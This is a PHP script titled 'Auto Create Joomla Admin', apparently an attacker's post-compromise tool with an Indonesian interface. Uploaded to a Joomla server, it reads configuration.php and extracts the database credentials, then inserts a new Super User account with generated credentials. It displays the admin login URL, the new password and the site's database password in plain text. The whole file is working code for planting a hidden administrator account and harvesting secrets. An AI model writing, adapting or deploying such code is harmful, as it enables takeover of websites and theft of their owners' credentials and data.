<?php
// admin_joomla_v1
// by z-One
error_reporting(E_ALL);
ini_set('display_errors', 1);
ini_set('display_startup_errors', 1);

echo "<!DOCTYPE html>
<html>
<head>
    <meta charset='UTF-8'>
    <title>Auto Create Joomla Admin</title>
    <style>
        body { font-family: monospace; background: #1e1e1e; color: #d4d4d4; padding: 20px; }
        .container { max-width: 900px; margin: 0 auto; background: #252526; padding: 20px; border-radius: 8px; }
        h1 { color: #4CAF50; border-bottom: 2px solid #4CAF50; padding-bottom: 10px; }
        .debug-line { padding: 3px 0; border-bottom: 1px solid #333; font-size: 13px; }
        .debug-line.error { color: #f48771; background: #2d1e1e; }
        .debug-line.success { color: #6a9955; }
        .debug-line.info { color: #9cdcfe; }
        .debug-line.warning { color: #dcdcaa; }
        .result-box { margin-top: 20px; padding: 15px; background: #2d2d30; border-radius: 4px; border-left: 4px solid #4CAF50; }
        .result-box.error { border-left-color: #f48771; }
        .label { color: #9cdcfe; font-weight: bold; display: inline-block; width: 120px; }
        .value { color: #d4d4d4; word-break: break-all; }
        .value a { color: #4CAF50; }
        .btn { background: #4CAF50; color: #fff; border: none; padding: 12px 30px; border-radius: 4px; font-size: 16px; cursor: pointer; width: 100%; }
        .btn:hover { background: #45a049; }
        .form-group { margin-bottom: 15px; }
        .form-group label { display: block; color: #d4d4d4; margin-bottom: 5px; }
        .form-group input { width: 100%; padding: 10px; background: #3c3c3c; color: #d4d4d4; border: 1px solid #555; border-radius: 4px; font-size: 14px; }
        .form-group input:focus { border-color: #4CAF50; outline: none; }
        .hint { font-size: 12px; color: #888; margin-top: 5px; }
        .debug-counter { color: #888; font-size: 11px; }
        .password-value { color: #ff6b6b; font-weight: bold; background: #2d1e1e; padding: 2px 8px; border-radius: 3px; }
    </style>
</head>
<body>
<div class='container'>
    <h1>Auto Create Joomla Admin</h1>";

$debugLines = [];
$debugCounter = 0;

function debug($message, $type = 'info', $showPassword = false) {
    global $debugLines, $debugCounter;
    $debugCounter++;
    $debugLines[] = [
        'num' => $debugCounter,
        'message' => $message,
        'type' => $type
    ];
    $class = '';
    switch($type) {
        case 'error': $class = 'error'; break;
        case 'success': $class = 'success'; break;
        case 'warning': $class = 'warning'; break;
        default: $class = 'info';
    }
    echo "<div class='debug-line {$class}'>";
    echo "<span class='debug-counter'>[#" . $debugCounter . "]</span> ";
    if ($showPassword) {
        echo htmlspecialchars($message);
    } else {
        echo htmlspecialchars($message);
    }
    echo "</div>";
    @ob_flush();
    flush();
}
debug("========================================", 'info');
debug("PHP Version: " . phpversion(), 'info');
debug("Document Root: " . $_SERVER['DOCUMENT_ROOT'], 'info');
debug("Script Directory: " . __DIR__, 'info');
debug("========================================", 'info');

$result = null;
$savedPath = '';

if ($_SERVER['REQUEST_METHOD'] === 'POST' && isset($_POST['create'])) {
    $joomlaPath = isset($_POST['joomla_path']) ? trim($_POST['joomla_path']) : '';
    $savedPath = $joomlaPath;
    $result = createAdmin($joomlaPath);
}

function createAdmin($joomlaPath) {
    $configFile = findJoomlaConfig($joomlaPath);
    
    if (!$configFile) {
        return ['error' => 'Tidak menemukan configuration.php'];
    }
    
    $config = detectConfigSimple($configFile);
    
    if (!$config) {
        return ['error' => 'Gagal membaca configuration.php'];
    }
    
    $creds = generateCredentials();
    
    try {
        $pdo = new PDO(
            "mysql:host={$config['host']};dbname={$config['db']};charset=utf8", 
            $config['user'], 
            $config['password']
        );
        $pdo->setAttribute(PDO::ATTR_ERRMODE, PDO::ERRMODE_EXCEPTION);
    } catch(PDOException $e) {
        return ['error' => 'Koneksi DB gagal: ' . $e->getMessage()];
    }

    try {
        $pdo->exec("SET SESSION sql_mode = ''");
    } catch(PDOException $e) {
    }
    
    $table = $config['prefix'];
    if (userExists($pdo, $table, $creds['username'], $creds['email'])) {
        $creds = generateCredentials();
    }
    
    $hashedPassword = password_hash($creds['password'], PASSWORD_BCRYPT);
    
    try {
        $sql = "INSERT INTO {$table}users (
            name, username, email, password, block, sendEmail, 
            registerDate, lastvisitDate, activation, params
        ) VALUES (?, ?, ?, ?, 0, 0, NOW(), '0000-00-00 00:00:00', '', '')";
        
        $stmt = $pdo->prepare($sql);
        $stmt->execute([
            $creds['name'],
            $creds['username'],
            $creds['email'],
            $hashedPassword
        ]);
        
        $userId = $pdo->lastInsertId();
        
        $groupId = getSuperAdminGroupId($pdo, $table);
        
        $sql = "INSERT INTO {$table}user_usergroup_map (user_id, group_id) VALUES (?, ?)";
        $stmt = $pdo->prepare($sql);
        $stmt->execute([$userId, $groupId]);
        
        $url = getBaseUrl() . '/administrator';
        
        return [
            'success' => true,
            'username' => $creds['username'],
            'password' => $creds['password'],
            'email' => $creds['email'],
            'user_id' => $userId,
            'url' => $url,
            'db_host' => $config['host'],
            'db_name' => $config['db'],
            'db_user' => $config['user'],
            'db_pass' => $config['password'],
            'config_path' => $configFile
        ];
        
    } catch(PDOException $e) {
        return ['error' => 'Gagal membuat user: ' . $e->getMessage()];
    }
}

function findJoomlaConfig($joomlaPath = '') {
    if (!empty($joomlaPath)) {
        $joomlaPath = rtrim($joomlaPath, '/');
        $files = [
            $joomlaPath . '/configuration.php',
            $joomlaPath . 'configuration.php'
        ];
        
        foreach ($files as $file) {
            if (file_exists($file)) {
                return $file;
            }
        }
    }
    
    $dirs = [
        __DIR__,
        $_SERVER['DOCUMENT_ROOT'],
        dirname(__DIR__),
        '/var/www/html',
        '/var/www'
    ];
    
    foreach ($dirs as $dir) {
        $file = rtrim($dir, '/') . '/configuration.php';
        if (file_exists($file)) {
            return $file;
        }
    }
    
    return false;
}

function detectConfigSimple($configFile) {
    $content = file_get_contents($configFile);
    if (!$content) {
        return false;
    }
    
    $config = [
        'host' => 'localhost',
        'user' => '',
        'password' => '',
        'db' => '',
        'prefix' => 'jos_'
    ];
    
    $lines = explode("\n", $content);
    foreach ($lines as $line) {
        $line = trim($line);

        if (strpos($line, '$host') !== false && strpos($line, 'public') !== false) {
            if (preg_match("/'([^']*)'/", $line, $match)) {
                $config['host'] = $match[1];
            }
        }

        if (strpos($line, '$user') !== false && strpos($line, 'public') !== false) {
            if (preg_match("/'([^']*)'/", $line, $match)) {
                $config['user'] = $match[1];
            }
        }
        if (strpos($line, '$password') !== false && strpos($line, 'public') !== false) {
            if (preg_match("/'([^']*)'/", $line, $match)) {
                $config['password'] = $match[1];
            }
        }
        if (strpos($line, 'public $db =') !== false || strpos($line, 'public $db ') !== false) {
            if (preg_match("/'([^']*)'/", $line, $match)) {
                $config['db'] = $match[1];
            }
        }
        if (strpos($line, '$dbprefix') !== false && strpos($line, 'public') !== false) {
            if (preg_match("/'([^']*)'/", $line, $match)) {
                $config['prefix'] = $match[1];
            }
        }
    }
    
    if (empty($config['db']) || empty($config['user']) || empty($config['password'])) {
        return false;
    }
    
    return $config;
}

function generateCredentials() {
    $random = substr(md5(uniqid()), 0, 6);
    $password = generateRandomPassword();
    return [
        'username' => 'admin_' . $random,
        'password' => $password,
        'email' => 'admin_' . $random . '@temp-' . date('Ymd') . '.com',
        'name' => 'Auto Admin ' . date('Y-m-d H:i')
    ];
}

function generateRandomPassword($length = 12) {
    $chars = 'abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789!@#$%^&*()';
    $password = '';
    for ($i = 0; $i < $length; $i++) {
        $password .= $chars[random_int(0, strlen($chars) - 1)];
    }
    return $password;
}

function userExists($pdo, $table, $username, $email) {
    $stmt = $pdo->prepare("SELECT COUNT(*) FROM {$table}users WHERE username = ? OR email = ?");
    $stmt->execute([$username, $email]);
    return $stmt->fetchColumn() > 0;
}

function getSuperAdminGroupId($pdo, $table) {
    $stmt = $pdo->query("SELECT id FROM {$table}usergroups WHERE title LIKE '%Super%' LIMIT 1");
    $result = $stmt->fetch(PDO::FETCH_ASSOC);
    return $result ? $result['id'] : 8;
}

function getBaseUrl() {
    $protocol = isset($_SERVER['HTTPS']) && $_SERVER['HTTPS'] === 'on' ? 'https' : 'http';
    return $protocol . '://' . $_SERVER['HTTP_HOST'];
}

if ($result && isset($result['error'])) {
    echo "<div class='result-box error'>";
    echo "<h3 style='color:#f48771;'>ERROR</h3>";
    echo "<div class='result-item'><span class='label'>Error:</span> <span class='value'>" . htmlspecialchars($result['error']) . "</span></div>";
    echo "</div>";
} elseif ($result && isset($result['success'])) {
    echo "<div class='result-box'>";
    echo "<h3 style='color:#6a9955;'>SUKSES - Admin Berhasil Dibuat!</h3>";
    echo "<div class='result-item'><span class='label'>Config Path:</span> <span class='value'>" . htmlspecialchars($result['config_path']) . "</span></div>";
    echo "<div class='result-item'><span class='label'>URL Login:</span> <span class='value'><a href='" . htmlspecialchars($result['url']) . "' target='_blank'>" . htmlspecialchars($result['url']) . "</a></span></div>";
    echo "<div class='result-item'><span class='label'>User:</span> <span class='value' id='username'>" . htmlspecialchars($result['username']) . "</span></div>";
    echo "<div class='result-item'><span class='label'>Pass:</span> <span class='value' id='password' style='color:#ff6b6b;font-weight:bold;'>" . htmlspecialchars($result['password']) . "</span></div>";
    echo "<div class='result-item'><span class='label'>Email:</span> <span class='value' id='email'>" . htmlspecialchars($result['email']) . "</span></div>";
    echo "<div class='result-item'><span class='label'>User ID:</span> <span class='value'>" . htmlspecialchars($result['user_id']) . "</span></div>";
    echo "<div style='margin-top:15px;padding:15px;background:#2d2d30;border-radius:4px;border:1px solid #555;'>";
    echo "<div style='font-weight:bold;margin-bottom:8px;color:#9cdcfe;'>Informasi Database</div>";
    echo "<div class='result-item'><span class='label'>username-db:</span> <span class='value'>" . htmlspecialchars($result['db_user']) . "</span></div>";
    echo "<div class='result-item'><span class='label'>host-db:</span> <span class='value'>" . htmlspecialchars($result['db_host']) . "</span></div>";
    echo "<div class='result-item'><span class='label'>pass-db:</span> <span class='value' id='db_pass' style='color:#ff6b6b;font-weight:bold;'>" . htmlspecialchars($result['db_pass']) . "</span></div>";
    echo "<div class='result-item'><span class='label'>name-db:</span> <span class='value'>" . htmlspecialchars($result['db_name']) . "</span></div>";
    echo "</div>";
    echo "</div>";
}

echo "<form method='POST' style='margin-top:20px;'>";
echo "<div class='form-group'>";
echo "<label>Path Folder Joomla</label>";
echo "<input type='text' name='joomla_path' placeholder='Contoh: /home/lockfast/public_html' value='" . htmlspecialchars($savedPath) . "'>";
echo "<div class='hint'>Kosongkan untuk auto detect</div>";
echo "</div>";
echo "<button type='submit' name='create' class='btn'>Buat Admin Baru</button>";
echo "</form>";

echo "<p style='color:#888;margin-top:20px;font-size:12px;'>Password digenerate otomatis setiap kali</p>";
echo "</div>";

?>
